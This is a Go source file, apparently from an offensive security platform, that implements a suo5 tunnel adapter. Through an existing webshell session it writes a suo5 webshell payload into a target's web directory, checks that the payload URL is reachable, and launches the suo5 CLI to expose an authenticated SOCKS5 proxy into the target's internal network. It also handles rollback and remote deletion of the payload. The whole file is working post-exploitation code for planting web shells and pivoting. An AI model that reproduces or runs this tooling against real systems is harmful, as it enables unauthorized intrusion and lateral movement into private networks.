// suo5.go 是「目标无出网」场景的隧道适配器。suo5 是 HTTP 隧道：单文件
// webshell payload 投到目标可 Web 访问路径，平台侧 suo5 CLI 经【入向】HTTP
// 与 payload 协商出 socks5——不依赖目标出网，只要立足点 webshell 活着、
// 平台能直连目标 Web 口即可。
//
// 与 chisel 适配器共用台账/端口池/巡检骨架（adapter 字段区分），差异层：
//  1. 无目标侧常驻进程：payload 由目标 Web 容器执行，平台侧只有 suo5 CLI
//     一个进程（ServerPID 记入 procs 台账）；
//  2. socks5 入口必带 --auth 鉴权（CLI 只认命令行，无 env 选项）；入口绑
//     127.0.0.1，口令随 deploy_params 完整持久化；
//  3. 重拉即重投：目标 payload 被删后重新部署会再次写入，天然覆盖「payload
//     被删则重投」；teardown 经会话删除远端 payload。
package tunnel

import (
	"context"
	"crypto/tls"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"time"

	"github.com/3169417664/kaiyang/db"
	"github.com/3169417664/kaiyang/session"
)

// defaultSuo5UpWait 是等 suo5 CLI 完成握手并起 socks 监听的上限（实测本机
// 回环握手数秒，真实目标留足余量）。
const defaultSuo5UpWait = 30 * time.Second

// suo5ProbeHTTP 是平台直连 HTTP 客户端（不经环境代理——目标是内网直连地址；
// 内网目标常见自签证书，payload 探测不校验链）。
var suo5ProbeHTTP = &http.Client{
	Timeout: 10 * time.Second,
	Transport: &http.Transport{
		Proxy:           nil,
		TLSClientConfig: &tls.Config{InsecureSkipVerify: tunnelTLSInsecure()},
	},
}

// SelectPayload 从 payloads 目录挑选与会话类型匹配的载荷（供部署/工具层用）。
func (m *Manager) SelectPayload(kind string) (file, name string, err error) {
	return SelectSuo5Payload(m.suo5PayloadsDir, kind)
}

// resolveSuo5Payload 补齐 payload 本地路径、远端随机名、URL 与 CLI 参数。
// 语言明确时拒绝跨语言载荷（避免把 aspx 投给 PHP 目标）。
func (m *Manager) resolveSuo5Payload(p *Plan, sess session.Session) error {
	if strings.TrimSpace(p.SessionKind) == "" {
		p.SessionKind = sess.Kind()
	}
	if p.PayloadName == "" && p.PayloadFile != "" {
		p.PayloadName = filepath.Base(p.PayloadFile)
	}
	oldExt := strings.ToLower(filepath.Ext(p.PayloadName))
	if p.PayloadFile == "" {
		file, name, err := SelectSuo5Payload(m.suo5PayloadsDir, p.SessionKind)
		if err != nil {
			return err
		}
		p.PayloadFile = file
		newExt := strings.ToLower(filepath.Ext(name))
		if p.PayloadName == "" {
			p.PayloadName = name
		} else if oldExt != newExt {
			ext := filepath.Ext(p.PayloadName)
			if ext == "" {
				p.PayloadName += newExt
			} else {
				p.PayloadName = strings.TrimSuffix(p.PayloadName, ext) + newExt
			}
			if p.PayloadURL != "" {
				u, uerr := Suo5PayloadURL(p.ShellURL, p.PayloadName)
				if uerr != nil {
					return uerr
				}
				p.PayloadURL = u
			}
		}
	} else {
		if !filepath.IsAbs(p.PayloadFile) {
			cand := filepath.Join(m.suo5PayloadsDir, p.PayloadFile)
			if _, err := os.Stat(cand); err == nil {
				p.PayloadFile = cand
			}
		}
		st, err := os.Stat(p.PayloadFile)
		if err != nil {
			return fmt.Errorf("suo5 payload 文件不可读 %s：检查 settings tunnel_suo5_payloads_dir / KAIYANG_SUO5_PAYLOADS_DIR 下的 suo5.php/jsp/aspx: %w", p.PayloadFile, err)
		}
		if st.IsDir() {
			return fmt.Errorf("suo5 payload 路径 %s 是目录，需要具体载荷文件", p.PayloadFile)
		}
	}
	lang := Suo5Lang(p.SessionKind)
	ext := strings.TrimPrefix(strings.ToLower(filepath.Ext(p.PayloadFile)), ".")
	if lang != "" && ext != "" && ext != lang {
		return fmt.Errorf("suo5 payload %s（.%s）与会话语言 %s 不匹配：请选择对应语言的载荷（suo5.%s）", p.PayloadFile, ext, lang, lang)
	}
	if p.PayloadName == "" {
		tag, err := randTag()
		if err != nil {
			return err
		}
		p.PayloadName = tag + filepath.Ext(p.PayloadFile)
	}
	if strings.TrimSpace(p.PayloadURL) == "" {
		u, err := Suo5PayloadURL(p.ShellURL, p.PayloadName)
		if err != nil {
			return err
		}
		p.PayloadURL = u
	}
	if len(p.ServerArgs) == 0 {
		p.ServerArgs = Suo5Args(p.PayloadURL, p.SocksPort, p.AuthUser, p.AuthPass)
	}
	return nil
}

// deploySuo5 是 suo5 适配器部署入口：校验依赖 → 建台账行 → 投 payload →
// 探 URL → 起 CLI → 决定性验证 → 标 alive；失败逐层回滚并删行。
func (m *Manager) deploySuo5(ctx context.Context, p *Plan) (*db.TunnelRecord, error) {
	if m.suo5Path == "" {
		return nil, fmt.Errorf("suo5 二进制缺失：安装 suo5 并设置 settings tunnel_suo5_path（或 KAIYANG_SUO5_PATH / 放入 data/tools/suo5）后重试")
	}
	if m.suo5PayloadsDir == "" {
		return nil, fmt.Errorf("suo5 payloads 目录缺失：把 suo5.php/jsp/aspx 放到 data/tools/suo5-payloads 或设置 settings tunnel_suo5_payloads_dir（或 KAIYANG_SUO5_PAYLOADS_DIR）后重试")
	}
	if p.Kind != KindSocks {
		return nil, fmt.Errorf("suo5 仅支持 kind=socks（HTTP 隧道）；单端口转发请用 adapter=chisel")
	}
	if p.SocksPort <= 0 {
		return nil, fmt.Errorf("计划缺 socks 入口端口（socks_port）")
	}
	if strings.TrimSpace(p.ShellURL) == "" {
		return nil, fmt.Errorf("计划缺 shell_url（立足点 webshell 地址），无法投递 suo5 payload")
	}
	sess, ok := m.sessions.Get(p.ViaSessionID)
	if !ok {
		return nil, fmt.Errorf("会话 %d 不在注册表，无法部署 suo5", p.ViaSessionID)
	}
	if err := m.resolveSuo5Payload(p, sess); err != nil {
		return nil, err
	}

	rec := &db.TunnelRecord{
		TaskID: p.TaskID, Kind: p.Kind, Adapter: p.Adapter,
		ListenHost: p.ListenHost, ListenPort: p.ListenPort,
		ViaSessionID: p.ViaSessionID, State: db.TunnelDeploying,
	}
	raw, _ := json.Marshal(p)
	rec.DeployParams = raw
	id, err := m.store.Create(ctx, rec)
	if err != nil {
		return nil, fmt.Errorf("台账落库失败: %w", err)
	}
	if err := m.deploySuo5Into(ctx, id, sess, p); err != nil {
		m.rollbackSuo5(ctx, id, sess, p)
		return nil, err
	}
	if err := m.store.UpdateState(ctx, id, db.TunnelAlive, ""); err != nil {
		log.Printf("[tunnel] 状态回写失败（id=%d）: %v", id, err)
	}
	return m.store.Get(ctx, id)
}

// deploySuo5Into 按层推进，每层成功即回写台账（供断链重拉）。
func (m *Manager) deploySuo5Into(ctx context.Context, id int64, sess session.Session, p *Plan) error {
	// 层 1：读本地载荷并经会话写入 webshell 同目录（session.WriteFile 分块、
	// 二进制安全）。远端目录取会话 cwd（webshell 所在目录）。
	data, err := os.ReadFile(p.PayloadFile)
	if err != nil {
		return fmt.Errorf("层 payload_read: 读本地 payload %s 失败: %w", p.PayloadFile, err)
	}
	if len(data) == 0 {
		return fmt.Errorf("层 payload_read: 本地 payload %s 为空", p.PayloadFile)
	}
	stdout, _, err := sess.Exec(ctx, "pwd", ProbeTimeout)
	if err != nil {
		return fmt.Errorf("层 payload_write: 目标侧定位 webshell 目录失败: %w", err)
	}
	dir, err := parsePwd(stdout)
	if err != nil {
		return fmt.Errorf("层 payload_write: %w", err)
	}
	p.PayloadPath = joinRemotePath(dir, p.PayloadName)
	if err := sess.WriteFile(ctx, p.PayloadPath, data); err != nil {
		return fmt.Errorf("层 payload_write: 会话写入 %s 失败: %w", p.PayloadPath, err)
	}
	m.saveParams(ctx, id, p)

	// 层 2：平台直连探测 payload URL（可达且非 404 证明文件在 Web 根下生效）。
	if err := probePayloadURL(ctx, p.PayloadURL); err != nil {
		return fmt.Errorf("层 payload_url: %w", err)
	}

	// 层 3：平台侧起 suo5 CLI（--auth 必启用，口令随 deploy_params 持久化）。
	proc, err := m.startProc(m.suo5Path, p.ServerArgs, p.ServerLog)
	if err != nil {
		return fmt.Errorf("层 cli_process: 启动失败: %w", err)
	}
	p.ServerPID = proc.PID()
	m.procs[id] = proc
	m.saveParams(ctx, id, p)
	if m.OnListenStart != nil {
		m.OnListenStart(p.ListenPort)
	}

	// 等 CLI 完成与 payload 的握手并起 socks 监听（suo5 起手先测连，失败会秒退）。
	entry := p.EntryAddr()
	deadline := time.Now().Add(m.Suo5UpWait)
	up := false
	for time.Now().Before(deadline) {
		if proc.Exited() {
			return fmt.Errorf("层 cli_process: suo5 CLI 秒退（握手/鉴权失败？日志 %s）", p.ServerLog)
		}
		conn, derr := net.DialTimeout("tcp", entry, m.DialEvery)
		if derr == nil {
			_ = conn.Close()
			up = true
			break
		}
		select {
		case <-ctx.Done():
			return ctx.Err()
		case <-time.After(m.DialEvery):
		}
	}
	if !up {
		return fmt.Errorf("层 cli_process: %v 内 socks 入口 %s 未起（日志 %s）", m.Suo5UpWait, entry, p.ServerLog)
	}

	// 层 4：决定性验证——经带鉴权的 socks5 真实 CONNECT 上游（webshell 宿主
	// 自身必可达），成功才证明「payload 生效 + 隧道双向承载」。入口起 ≠ 隧道通。
	if strings.TrimSpace(p.VerifyAddr) == "" {
		return fmt.Errorf("层 verify: 缺 verify_addr（webshell host:port），无法做决定性验证")
	}
	if err := DialSocks5Auth(entry, p.VerifyAddr, p.AuthUser, p.AuthPass, m.VerifyTimeout); err != nil {
		return fmt.Errorf("层 verify: 经 socks5 CONNECT %s 失败（入口起≠隧道通）: %w", p.VerifyAddr, err)
	}
	return nil
}

// rollbackSuo5 部署失败逐层回滚：杀 CLI → 删远端 payload → 删台账行。
// best-effort，每层失败只记日志继续收。
func (m *Manager) rollbackSuo5(ctx context.Context, id int64, sess session.Session, p *Plan) {
	log.Printf("[tunnel] suo5 部署失败逐层回滚（id=%d）", id)
	m.killServer(id, p)
	m.removePayload(ctx, sess, p)
	if p.ServerLog != "" {
		_ = os.Remove(p.ServerLog)
	}
	if err := m.store.Delete(ctx, id); err != nil {
		log.Printf("[tunnel] 台账行删除失败（id=%d）: %v", id, err)
	}
}

// removePayload 经会话删目标侧 payload（best-effort）。
func (m *Manager) removePayload(ctx context.Context, sess session.Session, p *Plan) {
	if strings.TrimSpace(p.PayloadPath) == "" {
		return
	}
	out, _, err := sess.Exec(ctx, remoteRemoveCmd(p.PayloadPath), ProbeTimeout)
	if err != nil {
		log.Printf("[tunnel] 删除目标 payload %s 失败: %v", p.PayloadPath, err)
		return
	}
	if strings.Contains(out, "KAIYANG_RM_FAIL") {
		log.Printf("[tunnel] 删除目标 payload %s 未确认: %s", p.PayloadPath, detailOf(out))
	}
}

// probePayloadURL 平台直连 GET payload URL：可达且非 404 即过。403/WAF 拦截
// 不在此判死——CLI 实际用带隧道参数的请求，最终由层 4 决定性验证裁决。
func probePayloadURL(ctx context.Context, rawURL string) error {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, rawURL, nil)
	if err != nil {
		return fmt.Errorf("payload URL 非法: %w", err)
	}
	resp, err := suo5ProbeHTTP.Do(req)
	if err != nil {
		return fmt.Errorf("payload URL %s 不可达（平台到目标 Web 口不通？）: %w", rawURL, err)
	}
	defer resp.Body.Close()
	_, _ = io.Copy(io.Discard, io.LimitReader(resp.Body, 4096))
	if resp.StatusCode == http.StatusNotFound {
		return fmt.Errorf("payload URL %s 返回 404（写入目录与 Web URL 不同根？）", rawURL)
	}
	return nil
}

// joinRemotePath 按目标侧目录形态拼路径（aspx 在 Windows，分隔符 \）。纯函数。
func joinRemotePath(dir, name string) string {
	dir = strings.TrimRight(dir, "/\\")
	if strings.Contains(dir, "\\") {
		return dir + `\` + name
	}
	return dir + "/" + name
}

// parsePwd 从 pwd 回显取目标侧工作目录（首个非空行），拒绝控制字符与双引号
// （防把目标回显内联进 Windows del 命令时破坏引号）。纯函数。
func parsePwd(out string) (string, error) {
	for _, line := range strings.Split(out, "\n") {
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		if strings.ContainsAny(line, "\x00\r\n\"") {
			return "", fmt.Errorf("目标侧工作目录含危险字符，拒绝内联: %q", line)
		}
		if !strings.HasPrefix(line, "/") && !(len(line) >= 3 && line[1] == ':' && (line[2] == '\\' || line[2] == '/')) {
			return "", fmt.Errorf("目标侧工作目录形态无法识别（需要绝对路径）: %q", line)
		}
		return line, nil
	}
	return "", fmt.Errorf("pwd 回显为空（通道异常？）")
}

// remoteRemoveCmd 生成目标侧 payload 删除命令（aspx/Windows 用 del，其余 rm）。
// 哨兵便于 teardown 留下可核对的清理证据。纯函数。
func remoteRemoveCmd(payloadPath string) string {
	if strings.HasSuffix(strings.ToLower(payloadPath), ".aspx") {
		return fmt.Sprintf(`del /f /q "%s" && echo KAIYANG_RM_OK || echo KAIYANG_RM_FAIL`, payloadPath)
	}
	return "rm -f " + shellQuote(payloadPath) + " && echo KAIYANG_RM_OK || echo KAIYANG_RM_FAIL"
}

// tunnelTLSInsecure 默认跳过 payload 探测的证书校验（内网目标常自签/IP 证书）；
// KAIYANG_TUNNEL_TLS_VERIFY=1 时强制校验。
func tunnelTLSInsecure() bool { return os.Getenv("KAIYANG_TUNNEL_TLS_VERIFY") != "1" }
